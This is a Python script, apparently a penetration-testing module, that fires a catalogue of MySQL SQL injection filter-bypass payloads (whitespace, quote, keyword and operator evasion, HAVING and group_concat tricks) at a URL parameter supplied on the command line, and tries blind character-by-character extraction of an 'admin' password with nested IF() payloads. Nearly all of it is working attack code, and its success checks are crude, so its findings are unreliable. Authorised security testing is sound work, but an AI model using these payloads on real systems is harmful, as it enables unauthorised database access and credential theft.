#!/usr/bin/env python3
"""
mysql_filter_bypass_test.py

MySQL Hard-Filtered SQL Injection Bypass Testing Module
Tests advanced filter evasion techniques for MySQL

Includes:
- Whitespace bypass (parentheses)
- Quote bypass (hex encoding)
- Keyword bypass (alternatives)
- Operator bypass (like, rlike, strcmp)
- Nested IF() functions
- Boolean operator alternatives
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote
from datetime import datetime
import binascii

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

def string_to_hex(s):
    """Convert string to MySQL hex format."""
    return '0x' + binascii.hexlify(s.encode()).decode()

# Filter bypass payloads organized by filter type
FILTER_BYPASS_PAYLOADS = {
    'no_whitespace': [
        # Use parentheses instead of spaces
        "(1)and(1)=(1)",
        "(1)and(1)=(0)union(select(1),database(),(1))",
        "(1)and(1)=(0)union(select(1),version(),(1))",
    ],
    'no_quotes': [
        # Use hex encoding instead of quotes
        "(1)and(1)=(0)union(select(1),table_name,(1)from(information_schema.tables)where(table_schema)=(0x74657374))",
        "(1)and(1)=(0)union(select(1),column_name,(1)from(information_schema.columns)where(table_name)=(0x7573657273))",
    ],
    'no_slashes': [
        # Avoid /* */ comments, use # or -- instead
        "(1)and(1)=(1)#",
        "(1)and(1)=(1)--",
    ],
    'no_and_or': [
        # Use && and || instead
        "(1)&&(1)=(1)",
        "(1)||(1)=(1)",
        "(1)&&(name)=(0x61646D696E)",
    ],
    'no_union_select': [
        # Use subqueries or direct column access
        "(id)&&(name)=(0x61646D696E)",
        "(if((name)like(0x61646D696E),id,0))",
    ],
    'no_where': [
        # Use HAVING instead
        "(0)union(select(table_schema),table_name,(0)from(information_schema.tables)having((table_schema)like(0x74657374)))",
    ],
    'no_limit': [
        # Use group_concat with mid/substr to limit output
        "(0)union(select(0),mid(group_concat(table_name),1,100),(0)from(information_schema.tables))",
    ],
    'no_equals': [
        # Use LIKE, RLIKE, or strcmp instead
        "(1)&&(name)like(0x61646D696E)",
        "(1)&&(name)rlike(0x61646D696E)",
        "(1)&&(strcmp(name,0x61646D696E))=(0)",
    ],
    'no_and_or_equals': [
        # Use nested IF() functions
        "(if(if((name)like(0x61646D696E),1,0),if(mid((password),1,1)like(0x61),id,0),0))",
    ],
    'nested_if': [
        # Complex nested IF for blind extraction
        "(if(if((name)like(0x61646D696E),1,0),if(mid((password),1,1)like(0x61),id,0),0))",
        "(if(if((name)like(0x61646D696E),1,0),if(mid((password),2,1)like(0x64),id,0),0))",
    ],
    'no_case': [
        # Use IF() instead of CASE
        "(if((name)like(0x61646D696E),id,0))",
        "(if(mid((password),1,1)like(0x61),1,0))",
    ],
}

def test_filter_bypass(endpoint_url, param_name, payload, bypass_type, session):
    """Test a specific filter bypass technique."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'payload': payload,
        'bypass_type': bypass_type,
        'status_code': None,
        'bypass_successful': False,
        'sqli_detected': False,
        'data_extracted': False,
        'error': None
    }
    
    # Build test URL
    if '?' in endpoint_url:
        test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
    else:
        test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
    
    try:
        resp = session.get(test_url, timeout=15, verify=False, allow_redirects=True)
        result['status_code'] = resp.status_code
        
        # Check for SQL injection indicators
        # 1. Successful query execution (different from error)
        if resp.status_code == 200:
            result['bypass_successful'] = True
            
            # 2. Data extraction indicators
            data_indicators = [
                'information_schema',
                'table_name',
                'column_name',
                'database',
                'version',
            ]
            
            if any(indicator in resp.text.lower() for indicator in data_indicators):
                result['sqli_detected'] = True
                result['data_extracted'] = True
            
            # 3. Username/password indicators (for nested IF tests)
            if 'admin' in resp.text.lower() or 'password' in resp.text.lower():
                result['sqli_detected'] = True
                result['data_extracted'] = True
        
        # 4. Error-based indicators
        sql_errors = [
            'mysql',
            'sql syntax',
            'database',
            'table',
            'column',
        ]
        
        for error in sql_errors:
            if error in resp.text.lower():
                result['sqli_detected'] = True
                break
    
    except Exception as e:
        result['error'] = str(e)
    
    return result

def test_blind_extraction(endpoint_url, param_name, table_name, field_name, char_pos, char_hex, session):
    """Test blind SQL injection character extraction using nested IF."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'table_name': table_name,
        'field_name': field_name,
        'char_pos': char_pos,
        'char_hex': char_hex,
        'match_found': False,
        'error': None
    }
    
    # Construct nested IF payload
    # Format: if(if((name)like(0x61646D696E),1,0),if(mid((password),1,1)like(0x61),id,0),0)
    table_hex = string_to_hex(table_name)
    field_hex = string_to_hex(field_name)
    
    # Simplified: assume we're extracting from known table/field
    payload = f"(if(if((name)like({table_hex}),1,0),if(mid(({field_name}),{char_pos},1)like({char_hex}),id,0),0))"
    
    try:
        if '?' in endpoint_url:
            test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
        else:
            test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
        
        resp = session.get(test_url, timeout=10, verify=False, allow_redirects=True)
        
        if resp.status_code == 200 and len(resp.text) > 0:
            # If character matches, we get a valid id, otherwise 0
            # Check if response indicates a match
            if 'admin' in resp.text.lower() or 'welcome' in resp.text.lower():
                result['match_found'] = True
    
    except Exception as e:
        result['error'] = str(e)
    
    return result

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 mysql_filter_bypass_test.py <BASE_URL> [endpoint] [param]")
        print("Example: python3 mysql_filter_bypass_test.py http://target.com /page.php id")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else '/page.php'
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'id'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"mysql_filter_bypass_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("MySQL Hard-Filtered SQL Injection Bypass Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print("")
    print("[*] ADVANCED MODULE - Testing filter evasion techniques")
    print("    Includes: whitespace, quotes, keywords, operators bypass")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'MySQLFilterBypassTest/1.0',
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test each filter bypass category
    for bypass_type, payloads in FILTER_BYPASS_PAYLOADS.items():
        print(f"[*] Testing {bypass_type} bypass...")
        for payload in payloads[:2]:  # Limit to 2 per type
            result = test_filter_bypass(full_endpoint, param_name, payload, bypass_type, session)
            all_results.append(result)
            
            if result.get('data_extracted'):
                print(f"  [CRITICAL] {bypass_type}: Data extraction successful!")
            elif result.get('sqli_detected'):
                print(f"  [✓] {bypass_type}: SQL injection detected")
            elif result.get('bypass_successful'):
                print(f"  [✓] {bypass_type}: Filter bypass successful")
    
    # Test blind extraction (sample)
    print("\n[*] Testing blind extraction with nested IF...")
    test_chars = [
        ('a', '0x61'),
        ('A', '0x41'),
        ('1', '0x31'),
    ]
    for char, char_hex in test_chars:
        result = test_blind_extraction(full_endpoint, param_name, 'admin', 'password', 1, char_hex, session)
        result['test_type'] = 'blind_extraction'
        all_results.append(result)
        
        if result.get('match_found'):
            print(f"  [✓] Possible character match: '{char}' (hex: {char_hex})")
    
    # Save results
    summary_path = os.path.join(results_dir, 'mysql_filter_bypass_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'bypasses_successful': len([r for r in all_results if r.get('bypass_successful')]),
            'sqli_detected': len([r for r in all_results if r.get('sqli_detected')]),
            'data_extracted': len([r for r in all_results if r.get('data_extracted')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  Bypasses successful: {len([r for r in all_results if r.get('bypass_successful')])}")
    print(f"  SQL injection detected: {len([r for r in all_results if r.get('sqli_detected')])}")
    print(f"  Data extracted: {len([r for r in all_results if r.get('data_extracted')])}")

if __name__ == "__main__":
    main()



